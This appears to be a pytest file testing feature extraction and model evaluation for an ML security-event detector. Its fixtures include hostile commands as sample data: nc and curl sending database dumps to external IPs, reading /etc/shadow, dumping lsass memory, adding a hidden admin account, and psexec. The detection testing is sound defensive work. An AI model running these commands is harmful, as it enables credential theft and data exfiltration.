import math
import numpy as np
import pytest

from backend.app.ml.feature_engineering import (
    DEFAULT_HIGH_RISK_PORTS,
    FEATURE_COLUMNS,
    FEATURE_COLUMNS_V2,
    extract_features,
    extract_features_dict,
    extract_features_from_event,
)
from backend.app.ml.predict import ml_service


def _assert_valid_v2_vector(vec: np.ndarray):
    assert isinstance(vec, np.ndarray)
    assert vec.shape == (1, 16)
    assert vec.dtype == np.float64
    assert np.all(np.isfinite(vec))


def test_ml_prediction_normal():
    normal_event = {
        "event_type": "DNS Query",
        "username": "alice",
        "source_ip": "10.0.1.20",
        "destination_ip": "10.0.1.1",
        "bytes_transferred": 200,
        "status": "Success",
    }
    res = ml_service.predict_event(normal_event)
    assert res is not None
    assert "attack_type" in res
    assert "anomaly_score" in res
    assert 0.0 <= res["confidence"] <= 1.0


def test_ml_prediction_brute_force():
    brute_event = {
        "timestamp": "2026-09-29T10:00:00Z",
        "event_type": "Failed Login",
        "username": "admin",
        "source_ip": "198.51.100.12",
        "destination_ip": "10.0.4.15",
        "status": "Failure",
        "failed_attempts_count": 25,
        "bytes_transferred": 1500,
    }
    history = [brute_event] * 8
    res = ml_service.predict_event(brute_event, history=history)
    assert res is not None
    assert res["is_suspicious"] is True
    assert res["attack_type"] in ["Brute Force", "Behavioral Anomaly", "Privilege Escalation"]


def test_v2_schema_order_and_determinism():
    assert len(FEATURE_COLUMNS_V2) == 16
    assert len(set(FEATURE_COLUMNS_V2)) == 16
    evt = {
        "timestamp": "2026-09-29T14:00:00Z",
        "source_ip": "10.0.1.25",
        "destination_ip": "10.0.1.1",
        "username": "sarah_m",
        "device": "workstation-01",
        "event_type": "DNS Query",
        "status": "Success",
        "port": 53,
        "bytes_transferred": 256,
    }
    vec1 = extract_features(evt)
    vec2 = extract_features(evt)
    _assert_valid_v2_vector(vec1)
    assert np.array_equal(vec1, vec2)

    d = extract_features_dict(evt)
    assert list(d.keys()) == FEATURE_COLUMNS_V2
    assert [d[k] for k in FEATURE_COLUMNS_V2] == vec1[0].tolist()


def test_v2_01_normal_event_no_history():
    evt = {
        "timestamp": "2026-09-29T14:00:00Z",
        "source_ip": "10.0.1.25",
        "destination_ip": "10.0.1.1",
        "username": "sarah_m",
        "device": "workstation-01",
        "event_type": "DNS Query",
        "status": "Success",
        "port": 53,
        "bytes_transferred": 256,
    }
    vec = extract_features(evt)
    _assert_valid_v2_vector(vec)
    d = extract_features_dict(evt)
    assert d["failed_login_count"] == 0.0
    assert d["unique_source_ips"] == 1.0
    assert d["request_count"] == 1.0
    assert d["distinct_dst_ports"] == 1.0
    assert math.isclose(d["log_bytes_transferred"], math.log1p(256), rel_tol=1e-9)
    assert d["bytes_out_ratio_window"] == 1.0
    assert d["destination_count"] == 1.0
    assert d["login_success_after_failures"] == 0.0
    assert d["event_frequency_per_min"] == 1.0
    assert d["unusual_time_indicator"] == 0.0
    assert d["privileged_command_flag"] == 0.0
    assert d["sensitive_resource_flag"] == 0.0
    assert d["high_risk_port_flag"] == 0.0
    assert d["is_external_dest_ip"] == 0.0
    assert d["internal_to_external_flag"] == 0.0
    assert d["is_auth_failure_event"] == 0.0


def test_v2_02_single_failed_login_with_failed_attempts_count():
    evt = {
        "timestamp": "2026-09-29T10:02:30Z",
        "source_ip": "198.51.100.42",
        "destination_ip": "10.0.4.15",
        "username": "user01",
        "event_type": "Failed Login",
        "status": "Failure",
        "port": 22,
        "bytes_transferred": 1280,
        "failed_attempts_count": 7,
    }
    vec = extract_features(evt)
    _assert_valid_v2_vector(vec)
    d = extract_features_dict(evt)
    assert d["failed_login_count"] == 7.0
    assert d["is_auth_failure_event"] == 1.0
    assert d["high_risk_port_flag"] == 1.0
    assert d["login_success_after_failures"] == 0.0


def test_v2_03_multiple_failed_logins_within_window():
    history = [
        {
            "timestamp": "2026-09-29T10:00:00Z",
            "source_ip": "198.51.100.12",
            "destination_ip": "10.0.4.15",
            "username": "admin_ops",
            "event_type": "Failed Login",
            "status": "Failure",
            "port": 22,
            "bytes_transferred": 1200,
        },
        {
            "timestamp": "2026-09-29T10:01:00Z",
            "source_ip": "198.51.100.12",
            "destination_ip": "10.0.4.15",
            "username": "admin_ops",
            "event_type": "Failed Login",
            "status": "Failure",
            "port": 22,
            "bytes_transferred": 1220,
        },
        {
            # Outside 15-minute sliding window (should be excluded)
            "timestamp": "2026-09-29T09:30:00Z",
            "source_ip": "198.51.100.12",
            "destination_ip": "10.0.4.15",
            "username": "admin_ops",
            "event_type": "Failed Login",
            "status": "Failure",
            "port": 22,
            "bytes_transferred": 1200,
        },
    ]
    current = {
        "timestamp": "2026-09-29T10:02:00Z",
        "source_ip": "198.51.100.12",
        "destination_ip": "10.0.4.15",
        "username": "admin_ops",
        "event_type": "Failed Login",
        "status": "Failure",
        "port": 22,
        "bytes_transferred": 1250,
    }
    vec = extract_features(current, history=history, window_minutes=15)
    _assert_valid_v2_vector(vec)
    d = extract_features_dict(current, history=history, window_minutes=15)
    assert d["failed_login_count"] == 3.0
    assert d["request_count"] == 3.0
    assert math.isclose(d["event_frequency_per_min"], 3.0 / 2.0, rel_tol=1e-9)


def test_v2_04_successful_login_after_failed_attempts():
    history = [
        {
            "timestamp": "2026-09-29T10:00:00Z",
            "source_ip": "198.51.100.42",
            "destination_ip": "10.0.4.15",
            "username": "user01",
            "event_type": "Failed Login",
            "status": "Failure",
            "port": 22,
            "failed_attempts_count": 5,
        }
    ]
    success_evt = {
        "timestamp": "2026-09-29T10:03:00Z",
        "source_ip": "198.51.100.42",
        "destination_ip": "10.0.4.15",
        "username": "user01",
        "event_type": "Successful Login",
        "status": "Success",
        "port": 22,
        "bytes_transferred": 4500,
    }
    d = extract_features_dict(success_evt, history=history)
    assert d["login_success_after_failures"] == 1.0
    assert d["is_auth_failure_event"] == 0.0
    assert d["failed_login_count"] == 5.0


def test_v2_05_normal_large_backup_transfer():
    history = [
        {
            "timestamp": "2026-09-29T11:50:00Z",
            "source_ip": "10.0.1.55",
            "destination_ip": "10.0.5.20",
            "username": "backup_service",
            "event_type": "File Synchronization",
            "status": "Success",
            "port": 443,
            "bytes_transferred": 1000000,
        }
    ]
    evt = {
        "timestamp": "2026-09-29T12:00:00Z",
        "source_ip": "10.0.1.55",
        "destination_ip": "10.0.5.20",
        "username": "backup_service",
        "device": "backup-node-01",
        "event_type": "File Synchronization",
        "status": "Success",
        "port": 443,
        "bytes_transferred": 1048576,
        "command": "/usr/bin/rsync -avz /var/log /backup/",
        "process_name": "rsync",
    }
    d = extract_features_dict(evt, history=history)
    assert math.isclose(d["log_bytes_transferred"], math.log1p(1048576), rel_tol=1e-9)
    assert math.isclose(d["bytes_out_ratio_window"], 1.048576, rel_tol=1e-6)
    assert d["is_external_dest_ip"] == 0.0
    assert d["internal_to_external_flag"] == 0.0
    assert d["privileged_command_flag"] == 0.0
    assert d["sensitive_resource_flag"] == 0.0


def test_v2_06_large_external_data_transfer():
    history = [
        {
            "timestamp": "2026-09-29T03:20:00Z",
            "source_ip": "10.0.4.15",
            "destination_ip": "10.0.4.20",
            "username": "user01",
            "port": 5432,
            "bytes_transferred": 4096,
        }
    ]
    evt = {
        "timestamp": "2026-09-29T03:25:00Z",
        "source_ip": "10.0.4.15",
        "destination_ip": "203.0.113.88",
        "username": "user01",
        "event_type": "Large Data Transfer",
        "status": "Success",
        "port": 4444,
        "bytes_transferred": 82450000,
        "command": "nc -w 3 203.0.113.88 4444 < backup_dump.sql.gz",
    }
    d = extract_features_dict(evt, history=history)
    assert d["is_external_dest_ip"] == 1.0
    assert d["internal_to_external_flag"] == 1.0
    assert d["high_risk_port_flag"] == 1.0
    assert d["unusual_time_indicator"] == 1.0
    assert d["bytes_out_ratio_window"] == 1000.0
    assert d["sensitive_resource_flag"] == 1.0


def test_v2_07_privileged_command_execution_and_no_false_match():
    for cmd in [
        "sudo /bin/bash -c 'chmod 777 /etc/sudoers.d/custom'",
        "su - root",
        "useradd -m -s /bin/bash hidden_admin",
        "powershell.exe -NoP -NonI -enc SQBFAFgA",
    ]:
        d = extract_features_dict({"command": cmd, "event_type": "Process Execution"})
        assert d["privileged_command_flag"] == 1.0, f"Expected privileged match for: {cmd}"

    # "su" inside "success" / "issue" must NOT trigger privileged_command_flag
    benign = extract_features_dict(
        {
            "command": "echo operation success without issue",
            "process_name": "backup_service",
            "event_type": "System Check",
        }
    )
    assert benign["privileged_command_flag"] == 0.0


def test_v2_08_sensitive_database_or_credential_access():
    for evt in [
        {"event_type": "Sensitive Access", "command": "psql -d production_vault -c 'SELECT * FROM customer_vault_records;'"},
        {"event_type": "File Read", "command": "cat /etc/shadow"},
        {"event_type": "Memory Access", "command": "procdump -ma lsass.exe lsass.dmp"},
        {"event_type": "Database Dump", "command": "pg_dump production_db > dump.sql"},
    ]:
        d = extract_features_dict(evt)
        assert d["sensitive_resource_flag"] == 1.0, f"Expected sensitive match for: {evt}"

    # Normal DB query must NOT trigger sensitive_resource_flag
    normal_db = extract_features_dict(
        {
            "event_type": "Database Query",
            "command": "SELECT id, name FROM public_catalog WHERE active = 1;",
            "process_name": "psql",
        }
    )
    assert normal_db["sensitive_resource_flag"] == 0.0


def test_v2_09_ssh_port_22_and_custom_ports():
    assert 22 in DEFAULT_HIGH_RISK_PORTS
    d_ssh = extract_features_dict({"port": 22})
    assert d_ssh["high_risk_port_flag"] == 1.0

    d_https = extract_features_dict({"port": 443})
    assert d_https["high_risk_port_flag"] == 0.0

    d_custom = extract_features_dict({"port": 8443}, high_risk_ports={8443})
    assert d_custom["high_risk_port_flag"] == 1.0


def test_v2_10_private_to_public_ip():
    # Cover all RFC1918 blocks (10/8, 172.16/12 including 172.20.x.x, 192.168/16) -> public IP
    for src in ["10.0.4.15", "172.20.10.5", "192.168.1.50"]:
        d = extract_features_dict({"source_ip": src, "destination_ip": "8.8.8.8"})
        assert d["is_external_dest_ip"] == 1.0
        assert d["internal_to_external_flag"] == 1.0

    # Internal-to-internal must be 0
    d_internal = extract_features_dict({"source_ip": "10.0.1.5", "destination_ip": "172.31.0.10"})
    assert d_internal["is_external_dest_ip"] == 0.0
    assert d_internal["internal_to_external_flag"] == 0.0


def test_v2_11_loopback_ip_addresses():
    for src, dst in [("127.0.0.1", "127.0.0.1"), ("::1", "::1"), ("10.0.0.5", "127.0.0.1")]:
        d = extract_features_dict({"source_ip": src, "destination_ip": dst})
        assert d["is_external_dest_ip"] == 0.0
        assert d["internal_to_external_flag"] == 0.0


def test_v2_12_ipv6_addresses():
    # Private IPv6 ULA/Link-local -> Public IPv6
    d_v6_out = extract_features_dict({"source_ip": "fc00::10", "destination_ip": "2001:4860:4860::8888"})
    assert d_v6_out["is_external_dest_ip"] == 1.0
    assert d_v6_out["internal_to_external_flag"] == 1.0

    # Private IPv6 -> Private IPv6
    d_v6_int = extract_features_dict({"source_ip": "fe80::1", "destination_ip": "fd00::20"})
    assert d_v6_int["is_external_dest_ip"] == 0.0
    assert d_v6_int["internal_to_external_flag"] == 0.0


def test_v2_13_invalid_or_missing_ip_addresses():
    for bad in [None, "", "not-an-ip", "999.999.999.999", "10.0.0.1/24"]:
        vec = extract_features({"source_ip": bad, "destination_ip": bad})
        _assert_valid_v2_vector(vec)
        d = extract_features_dict({"source_ip": bad, "destination_ip": bad})
        assert d["is_external_dest_ip"] == 0.0
        assert d["internal_to_external_flag"] == 0.0


def test_v2_14_missing_or_malformed_timestamps():
    for ts in [None, "", "invalid-ts", 12345]:
        vec = extract_features({"timestamp": ts, "username": "alice"})
        _assert_valid_v2_vector(vec)
        d = extract_features_dict({"timestamp": ts, "username": "alice"})
        assert d["unusual_time_indicator"] == 0.0


def test_v2_15_empty_history_and_incomplete_event():
    for empty_evt in [{}, None]:
        vec = extract_features(empty_evt, history=[])
        _assert_valid_v2_vector(vec)
        d = extract_features_dict(empty_evt, history=[])
        assert d["request_count"] == 1.0
        assert d["bytes_out_ratio_window"] == 0.0
        assert d["log_bytes_transferred"] == 0.0


def test_v2_16_unrelated_historical_events_ignored():
    history = [
        {
            "timestamp": "2026-09-29T10:00:00Z",
            "source_ip": "198.51.100.99",
            "destination_ip": "10.0.4.15",
            "username": "attacker_x",
            "device": "auth-gateway-01",
            "event_type": "Failed Login",
            "status": "Failure",
            "port": 22,
            "bytes_transferred": 50000000,
            "failed_attempts_count": 30,
        }
    ]
    benign_user_evt = {
        "timestamp": "2026-09-29T10:01:00Z",
        "source_ip": "10.0.1.25",
        "destination_ip": "10.0.4.15",
        "username": "sarah_m",
        "device": "auth-gateway-01",
        "event_type": "Successful Login",
        "status": "Success",
        "port": 443,
        "bytes_transferred": 2048,
    }
    vec = extract_features(benign_user_evt, history=history)
    _assert_valid_v2_vector(vec)
    d = extract_features_dict(benign_user_evt, history=history)
    assert d["failed_login_count"] == 0.0
    assert d["login_success_after_failures"] == 0.0
    assert d["request_count"] == 1.0
    assert d["unique_source_ips"] == 1.0


def test_legacy_v1_adapter_compatibility():
    evt = {
        "timestamp": "2026-09-29T14:00:00Z",
        "source_ip": "10.0.1.25",
        "destination_ip": "10.0.1.1",
        "username": "sarah_m",
        "event_type": "DNS Query",
        "status": "Success",
        "bytes_transferred": 256,
    }
    v1_vec = extract_features_from_event(evt)
    assert v1_vec.shape == (1, len(FEATURE_COLUMNS))
    assert v1_vec.dtype == np.float32
    assert np.all(np.isfinite(v1_vec))


# ---------------------------------------------------------------------------
# Phase 3 Tests: V2 Event-Stream Dataset, Leakage Prevention & Candidate Model
# ---------------------------------------------------------------------------

def test_phase3_dataset_reproducibility_and_schema():
    from backend.app.ml.generate_dataset import (
        CLASSES,
        build_v2_feature_dataset,
        generate_raw_event_sessions,
    )

    raw_a = generate_raw_event_sessions(seed=42)
    raw_b = generate_raw_event_sessions(seed=42)
    assert raw_a == raw_b
    assert 15000 <= len(raw_a) <= 25000

    # Valid session identifiers and chronological sorting per session
    sessions_seen = {}
    for evt in raw_a:
        sid = evt.get("session_id")
        assert isinstance(sid, str) and len(sid) > 0
        sessions_seen.setdefault(sid, []).append(evt["timestamp"])
    for sid, ts_list in sessions_seen.items():
        assert ts_list == sorted(ts_list), f"Session {sid} is not sorted chronologically"

    # Build V2 features on a representative subset of sessions (all 5 classes) and verify
    # row-by-row identity with direct extract_features(event, history) calls.
    sample_events = []
    for cls in CLASSES:
        cls_events = [e for e in raw_a if e["label"] == cls]
        assert len(cls_events) > 0
        first_sid = cls_events[0]["session_id"]
        sample_events.extend([e for e in raw_a if e["session_id"] == first_sid])

    df_sub, meta = build_v2_feature_dataset(sample_events)
    assert list(df_sub.columns) == ["event_id", "session_id", "timestamp", *FEATURE_COLUMNS_V2, "attack_type"]
    assert set(df_sub["attack_type"].unique()) == set(CLASSES)
    X_sub = np.asarray(df_sub[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    assert np.all(np.isfinite(X_sub))

    # Direct verification against extract_features()
    for sid in df_sub["session_id"].unique():
        sess_raw = sorted([e for e in sample_events if e["session_id"] == sid], key=lambda x: x["timestamp"])
        sess_df = df_sub[df_sub["session_id"] == sid].reset_index(drop=True)
        hist = []
        for idx, evt in enumerate(sess_raw):
            expected = extract_features(evt, history=hist)[0]
            actual = np.asarray(sess_df.loc[idx, FEATURE_COLUMNS_V2].values, dtype=np.float64)
            assert np.allclose(actual, expected, atol=1e-12)
            hist.append(evt)


def test_phase3_saved_csv_and_leakage_free_split():
    import pandas as pd
    from backend.app.ml.generate_dataset import CLASSES, V2_FEATURES_CSV
    from backend.app.ml.train_v2 import split_sessions_60_20_20

    df = pd.read_csv(V2_FEATURES_CSV)
    assert set(df["attack_type"].unique()) == set(CLASSES)
    assert list(df.columns[3:-1]) == FEATURE_COLUMNS_V2
    X = np.asarray(df[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    assert np.all(np.isfinite(X))

    df_train, df_val, df_test = split_sessions_60_20_20(df, seed=42)
    s_tr = set(df_train["session_id"])
    s_va = set(df_val["session_id"])
    s_te = set(df_test["session_id"])

    assert len(s_tr) > 0 and len(s_va) > 0 and len(s_te) > 0
    assert s_tr.isdisjoint(s_va)
    assert s_tr.isdisjoint(s_te)
    assert s_va.isdisjoint(s_te)
    assert set(df_train["attack_type"].unique()) == set(CLASSES)
    assert set(df_val["attack_type"].unique()) == set(CLASSES)
    assert set(df_test["attack_type"].unique()) == set(CLASSES)


def test_phase3_v2_artifacts_preprocessing_isolation_and_v1_preservation():
    import hashlib
    import json
    import os
    import joblib
    import pandas as pd
    from backend.app.ml.generate_dataset import CLASSES, DATASETS_DIR, V2_FEATURES_CSV
    from backend.app.ml.train_v2 import MODELS_ROOT, V2_ARTIFACT_DIR, split_sessions_60_20_20

    # 1. Verify active.json does NOT exist (V2 remains candidate only)
    assert not os.path.exists(os.path.join(MODELS_ROOT, "active.json"))

    # 2. Verify untouched V1 artifacts & V1 dataset checksums
    expected_v1_hashes = {
        os.path.join(MODELS_ROOT, "feature_scaler.joblib"): "0AAC275A37F6525F49E81DC98F3CFC877A131F171A9C423E9D99979E90474AC7",
        os.path.join(MODELS_ROOT, "iso_forest.joblib"): "7D400CDB630205B8106804FABCD6B049F8E254C74DC402C03C3D8683F759B83A",
        os.path.join(MODELS_ROOT, "rf_classifier.joblib"): "E5EB37CC1D16F93BCA636832A59605A2DF3D60983AE6EFC75B5C919863BD36A7",
        os.path.join(DATASETS_DIR, "security_events_training.csv"): "4D4D97B380EDB03E1399F9866330E50AF811D32F564D1557E991DADE1B87644D",
    }
    for fpath, expected_hash in expected_v1_hashes.items():
        h = hashlib.sha256()
        with open(fpath, "rb") as f:
            for chunk in iter(lambda: f.read(65536), b""):
                h.update(chunk)
        assert h.hexdigest().upper() == expected_hash, f"V1 artifact modified: {fpath}"

    # 3. Verify all V2 candidate artifacts exist & load independently
    required_files = [
        "rf_pipeline.joblib",
        "feature_schema.json",
        "dataset_metadata.json",
        "training_config.json",
        "evaluation_report.json",
        "feature_importance.json",
    ]
    for fname in required_files:
        assert os.path.exists(os.path.join(V2_ARTIFACT_DIR, fname)), f"Missing {fname}"

    with open(os.path.join(V2_ARTIFACT_DIR, "feature_schema.json"), "r", encoding="utf-8") as f:
        schema = json.load(f)
    assert schema["feature_columns"] == FEATURE_COLUMNS_V2

    pipe = joblib.load(os.path.join(V2_ARTIFACT_DIR, "rf_pipeline.joblib"))
    assert pipe.named_steps["classifier"].n_features_in_ == len(FEATURE_COLUMNS_V2)

    # 4. Verify preprocessing imputer statistics match the 60% training split strictly
    df = pd.read_csv(V2_FEATURES_CSV)
    df_train, _, _ = split_sessions_60_20_20(df, seed=42)
    X_train = np.asarray(df_train[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    expected_train_median = np.nanmedian(X_train, axis=0)
    assert np.allclose(pipe.named_steps["imputer"].statistics_, expected_train_median, atol=1e-12)

    # 5. Smoke test independent V2 prediction via extract_features()
    sample_evt = {
        "timestamp": "2026-09-29T10:02:30Z",
        "source_ip": "198.51.100.42",
        "destination_ip": "10.0.4.15",
        "username": "user01",
        "device": "endpoint-03",
        "event_type": "Failed Login",
        "status": "Failure",
        "port": 22,
        "bytes_transferred": 1280,
        "failed_attempts_count": 12,
    }
    vec = extract_features(sample_evt)
    pred = pipe.predict(vec)[0]
    proba = pipe.predict_proba(vec)[0]
    assert pred in CLASSES
    assert math.isclose(float(np.sum(proba)), 1.0, rel_tol=1e-6)


# ---------------------------------------------------------------------------
# Phase 4 Tests: Cold-Start Coverage, Isolation Forest V2 & Combined Triage
# ---------------------------------------------------------------------------

def test_phase4_cold_start_dataset_coverage():
    from backend.app.ml.generate_dataset import CLASSES, generate_raw_event_sessions

    raw = generate_raw_event_sessions(seed=42)
    cold_sessions = {}
    for evt in raw:
        if evt["session_id"].startswith("SESS-COLD-"):
            cold_sessions.setdefault(evt["session_id"], []).append(evt)

    assert len(cold_sessions) >= 500
    cold_classes = {evts[0]["label"] for evts in cold_sessions.values()}
    assert cold_classes == set(CLASSES)
    for sid, evts in cold_sessions.items():
        assert len(evts) == 1, f"Cold-start session {sid} should have exactly 1 event"


def test_phase4_isolation_forest_training_isolation_and_scoring():
    import json
    import os
    import joblib
    import pandas as pd
    from backend.app.ml.generate_dataset import V2_FEATURES_CSV
    from backend.app.ml.train_v2 import V2_ARTIFACT_DIR, split_sessions_60_20_20
    from backend.app.ml.v2_evaluator import raw_decision_to_anomaly_score

    for fname in [
        "iso_pipeline.joblib",
        "iso_evaluation_report.json",
        "threshold_evaluation_report.json",
        "cold_start_evaluation_report.json",
        "combined_detection_report.json",
    ]:
        assert os.path.exists(os.path.join(V2_ARTIFACT_DIR, fname)), f"Missing {fname}"
    assert os.path.isdir(os.path.join(V2_ARTIFACT_DIR, "phase3_baseline"))

    iso_pipe = joblib.load(os.path.join(V2_ARTIFACT_DIR, "iso_pipeline.joblib"))
    assert iso_pipe.named_steps["detector"].n_features_in_ == len(FEATURE_COLUMNS_V2)

    # Verify Isolation Forest fitted strictly on Normal training rows only
    df = pd.read_csv(V2_FEATURES_CSV)
    df_train, _, _ = split_sessions_60_20_20(df, seed=42)
    normal_train = df_train[df_train["attack_type"] == "Normal"]
    X_normal_train = np.asarray(normal_train[FEATURE_COLUMNS_V2].values, dtype=np.float64)

    assert np.allclose(iso_pipe.named_steps["imputer"].statistics_, np.nanmedian(X_normal_train, axis=0), atol=1e-12)
    assert np.allclose(iso_pipe.named_steps["scaler"].mean_, np.mean(X_normal_train, axis=0), atol=1e-10)

    with open(os.path.join(V2_ARTIFACT_DIR, "iso_evaluation_report.json"), "r", encoding="utf-8") as f:
        iso_rep = json.load(f)
    assert iso_rep["training_data_isolation"]["normal_training_samples_used"] == len(normal_train)
    assert iso_rep["training_data_isolation"]["attack_training_samples_excluded"] == len(df_train) - len(normal_train)
    assert iso_rep["training_data_isolation"]["validation_or_test_used_in_fit"] is False

    # Verify scoring direction: negative decision (outlier) > 0.5 > positive decision (inlier)
    assert math.isclose(raw_decision_to_anomaly_score(0.0), 0.5, rel_tol=1e-9)
    assert raw_decision_to_anomaly_score(-0.2) > 0.5
    assert raw_decision_to_anomaly_score(0.2) < 0.5


def test_phase4_v2_evaluator_independence_thresholds_and_cold_start():
    from backend.app.ml.v2_evaluator import V2CandidateEvaluator, interpret_combined_detection

    evaluator = V2CandidateEvaluator()
    assert evaluator.is_loaded is True

    # Five-class & cold-start checks
    normal_backup = {
        "timestamp": "2026-09-22T07:25:00Z",
        "source_ip": "10.0.1.55",
        "destination_ip": "10.0.5.20",
        "username": "backup_service",
        "device": "backup-node-01",
        "event_type": "File Synchronization",
        "status": "Success",
        "port": 443,
        "bytes_transferred": 1048576,
        "command": "/usr/bin/rsync -avz /var/log /backup/",
        "process_name": "rsync",
    }
    res_norm = evaluator.evaluate_event(normal_backup, history=[])
    assert res_norm["rf_predicted_class"] == "Normal"
    assert res_norm["iso_anomaly_decision"] is False
    assert res_norm["combined_interpretation"]["combined_verdict"] == "BENIGN_CONSENSUS"

    brute_cold = {
        "timestamp": "2026-09-22T10:02:30Z",
        "source_ip": "198.51.100.42",
        "destination_ip": "10.0.4.15",
        "username": "user01",
        "device": "endpoint-03",
        "event_type": "Failed Login",
        "status": "Failure",
        "port": 22,
        "bytes_transferred": 1280,
        "failed_attempts_count": 7,
    }
    res_brute = evaluator.evaluate_event(brute_cold, history=[])
    assert res_brute["rf_predicted_class"] == "Brute Force"
    assert res_brute["iso_anomaly_decision"] is True

    # Threshold independence: raising threshold flips iso_anomaly_decision without altering rf_predicted_class
    res_brute_strict = evaluator.evaluate_event(brute_cold, history=[], threshold=0.95)
    assert res_brute_strict["rf_predicted_class"] == res_brute["rf_predicted_class"]
    assert res_brute_strict["iso_anomaly_score"] == res_brute["iso_anomaly_score"]
    assert res_brute_strict["iso_anomaly_decision"] is False
    assert res_brute_strict["combined_interpretation"]["combined_verdict"] == "CLASSIFIER_THREAT_INLIER"

    exfil_cold = {
        "timestamp": "2026-09-22T10:07:50Z",
        "source_ip": "10.0.4.15",
        "destination_ip": "198.51.100.42",
        "username": "user01",
        "device": "endpoint-03",
        "event_type": "Large Data Transfer",
        "status": "Success",
        "port": 4444,
        "bytes_transferred": 82450000,
        "command": "curl -X POST https://198.51.100.42:4444/upload -d @vault_dump.tar.gz",
        "process_name": "curl",
    }
    res_exfil = evaluator.evaluate_event(exfil_cold, history=[])
    assert res_exfil["rf_predicted_class"] == "Data Exfiltration"

    priv_cold = {
        "timestamp": "2026-09-22T10:05:10Z",
        "source_ip": "10.0.4.15",
        "destination_ip": "10.0.4.15",
        "username": "user01",
        "device": "endpoint-03",
        "event_type": "Privileged Activity",
        "status": "Success",
        "port": 0,
        "bytes_transferred": 12000,
        "command": "sudo cat /etc/shadow && whoami /priv",
        "process_name": "sudo",
    }
    res_priv = evaluator.evaluate_event(priv_cold, history=[])
    assert res_priv["rf_predicted_class"] == "Privilege Escalation"

    lat_cold = {
        "timestamp": "2026-09-22T02:15:00Z",
        "source_ip": "10.0.1.30",
        "destination_ip": "10.0.4.20",
        "username": "user01",
        "device": "workstation-03",
        "event_type": "SMB Connection",
        "status": "Success",
        "port": 445,
        "bytes_transferred": 45000,
        "command": "psexec \\\\10.0.4.20 cmd.exe",
        "process_name": "psexec.exe",
    }
    res_lat = evaluator.evaluate_event(lat_cold, history=[])
    assert res_lat["rf_predicted_class"] == "Lateral Movement"

    # Combined interpretation check for Normal prediction + High anomaly
    novel = interpret_combined_detection("Normal", 0.65, True, 0.72)
    assert novel["combined_verdict"] == "BEHAVIORAL_ANOMALY_REVIEW"
    assert novel["alert_recommended"] is True


def test_phase4_missing_model_handling(tmp_path):
    from backend.app.ml.v2_evaluator import ModelArtifactsUnavailableError, V2CandidateEvaluator

    missing_eval = V2CandidateEvaluator(artifacts_dir=str(tmp_path))
    assert missing_eval.is_loaded is False

    res = missing_eval.evaluate_event({"event_type": "DNS Query"})
    assert res["service_status"] == "MODELS_UNAVAILABLE"
    assert res["rf_predicted_class"] is None
    assert res["iso_anomaly_decision"] is None

    with pytest.raises(ModelArtifactsUnavailableError):
        missing_eval.evaluate_event({"event_type": "DNS Query"}, raise_on_unavailable=True)


def test_phase4_1_validation_only_threshold_selection():
    import inspect
    from backend.app.ml.train_v2 import select_isolation_forest_on_validation

    sig = inspect.signature(select_isolation_forest_on_validation)
    param_names = set(sig.parameters.keys())
    assert "X_test" not in param_names
    assert "y_test" not in param_names
    assert "X_val" in param_names and "y_val" in param_names

    rng = np.random.default_rng(123)
    X_train_normal = rng.normal(loc=0.0, scale=0.4, size=(120, len(FEATURE_COLUMNS_V2)))
    X_val_norm = rng.normal(loc=0.0, scale=0.4, size=(40, len(FEATURE_COLUMNS_V2)))
    X_val_atk = rng.normal(loc=3.5, scale=0.6, size=(40, len(FEATURE_COLUMNS_V2)))
    X_val = np.vstack([X_val_norm, X_val_atk])
    y_val = np.array(["Normal"] * 40 + ["Brute Force"] * 40, dtype=str)
    val_is_cold = np.array([i % 4 == 0 for i in range(80)], dtype=bool)

    pipe, contam, threshold, parts, thr_report = select_isolation_forest_on_validation(
        X_train_normal=X_train_normal,
        n_attack_excluded=50,
        X_val=X_val,
        y_val=y_val,
        val_is_cold=val_is_cold,
        seed=42,
        max_normal_fpr=0.08,
    )
    assert pipe is not None
    assert contam in [0.01, 0.03, 0.05, 0.08, 0.10]
    assert threshold in [0.45, 0.48, 0.50, 0.52, 0.55, 0.60, 0.65]
    assert thr_report["threshold_selection_split"] == "validation_only"
    assert thr_report["test_set_used_in_threshold_selection"] is False
    assert "held_out_test_threshold_sweep" not in thr_report
    assert parts["training_metrics"]["normal_training_samples_used"] == 120
    assert parts["training_metrics"]["validation_or_test_used_in_fit"] is False


def test_phase4_1_threshold_and_iso_reports_consistency():
    import json
    import os
    from backend.app.ml.v2_evaluator import V2CandidateEvaluator

    v2_dir = os.path.join(
        os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
        "app", "ml", "models", "v2.0.0",
    )
    with open(os.path.join(v2_dir, "training_config.json"), "r", encoding="utf-8") as f:
        train_cfg = json.load(f)
    with open(os.path.join(v2_dir, "threshold_evaluation_report.json"), "r", encoding="utf-8") as f:
        thr_rep = json.load(f)
    with open(os.path.join(v2_dir, "iso_evaluation_report.json"), "r", encoding="utf-8") as f:
        iso_rep = json.load(f)

    assert "held_out_test_threshold_sweep" not in thr_rep
    assert thr_rep["threshold_selection_split"] == "validation_only"
    assert thr_rep["test_set_used_in_threshold_selection"] is False

    evaluator = V2CandidateEvaluator(artifacts_dir=v2_dir)
    expected_thr = float(thr_rep["selected_threshold"])
    expected_contam = float(thr_rep["selected_contamination"])

    assert evaluator.anomaly_threshold == expected_thr
    assert float(train_cfg["isolation_forest"]["selected_threshold"]) == expected_thr
    assert float(train_cfg["isolation_forest"]["selected_contamination"]) == expected_contam
    assert float(iso_rep["selected_configuration"]["selected_threshold"]) == expected_thr
    assert float(iso_rep["selected_configuration"]["selected_contamination"]) == expected_contam

    for section in ("training_metrics", "validation_metrics", "held_out_test_metrics", "untouched_post_freeze_evaluation_metrics"):
        assert section in iso_rep
    assert iso_rep["held_out_test_metrics"]["evaluation_status"] == "PREVIOUSLY_INSPECTED_IN_PHASE_4_RE_EVALUATED_AT_FROZEN_THRESHOLD"
    assert iso_rep["untouched_post_freeze_evaluation_metrics"]["evaluation_status"] == "UNTOUCHED_FIRST_LOOK_POST_FREEZE"
    assert iso_rep["held_out_test_metrics"]["frozen_threshold_evaluated"] == expected_thr
    assert iso_rep["untouched_post_freeze_evaluation_metrics"]["frozen_threshold_evaluated"] == expected_thr


def test_phase4_1_safety_v1_untouched_and_archives_preserved():
    import hashlib
    import os

    backend_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    models_dir = os.path.join(backend_dir, "app", "ml", "models")
